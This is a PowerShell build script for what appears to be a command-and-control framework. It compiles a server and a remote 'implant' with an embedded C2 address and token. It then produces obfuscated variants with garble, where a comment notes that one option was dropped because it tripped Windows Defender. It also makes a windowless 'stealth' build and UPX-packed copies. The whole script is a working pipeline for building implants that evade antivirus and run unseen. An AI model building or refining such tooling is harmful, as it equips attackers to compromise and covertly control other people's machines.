param(
    [string]$C2 = "https://127.0.0.1:8443",
    [string]$Token = "",
    [string]$Version = "1.0.0"
)

$ErrorActionPreference = "Stop"
$root = Split-Path -Parent $PSScriptRoot
Set-Location $root

if (-not (Test-Path "web\dist\index.html")) {
    Push-Location web
    npm run build
    Pop-Location
}

$ld = "-s -w -X main.version=$Version -X main.defaultC2=$C2 -X main.defaultToken=$Token"
New-Item -ItemType Directory -Force -Path "bin", ".tmp" | Out-Null
$env:GOTMPDIR = (Join-Path $root ".tmp")

Write-Host "[*] server.exe"
go build -trimpath -ldflags "-s -w" -o bin/server.exe ./cmd/server

Write-Host "[*] implant.exe (raw)"
go build -trimpath -ldflags $ld -o bin/implant.exe ./cmd/implant

$garble = Join-Path (go env GOPATH) "bin\garble.exe"
if (-not (Test-Path $garble)) {
    Write-Host "[*] installing garble"
    go install mvdan.cc/garble@latest
}
if (-not (Test-Path $garble)) {
    throw "garble.exe not found at $garble"
}

# -literals without -tiny: the -tiny output triggered host Defender during linking.
Write-Host "[*] implant-garbled.exe (garble -literals)"
& $garble -literals -seed=random build -trimpath -ldflags $ld -o bin/implant-garbled.exe ./cmd/implant
if ($LASTEXITCODE -ne 0) { throw "garble build failed" }

Write-Host "[*] implant-stealth.exe (garble + windowsgui)"
$stealthLd = "$ld -H=windowsgui"
& $garble -literals -seed=random build -trimpath -ldflags $stealthLd -o bin/implant-stealth.exe ./cmd/implant
if ($LASTEXITCODE -ne 0) { throw "garble stealth build failed" }

$upx = Join-Path $root "tools\upx-5.3.1-win64\upx.exe"
if (Test-Path $upx) {
    Write-Host "[*] UPX packing variants"
    Copy-Item -Force bin/implant-garbled.exe bin/implant-garbled-upx.exe
    Copy-Item -Force bin/implant-stealth.exe bin/implant-stealth-upx.exe
    & $upx --best --lzma -q bin/implant-garbled-upx.exe
    if ($LASTEXITCODE -ne 0) { throw "upx failed for garbled build" }
    & $upx --best --lzma -q bin/implant-stealth-upx.exe
    if ($LASTEXITCODE -ne 0) { throw "upx failed for stealth build" }
} else {
    Write-Warning "UPX not found at $upx; skipping packed variants"
}

Get-ChildItem bin\*.exe | Sort-Object Name | Format-Table Name, Length, LastWriteTime -AutoSize
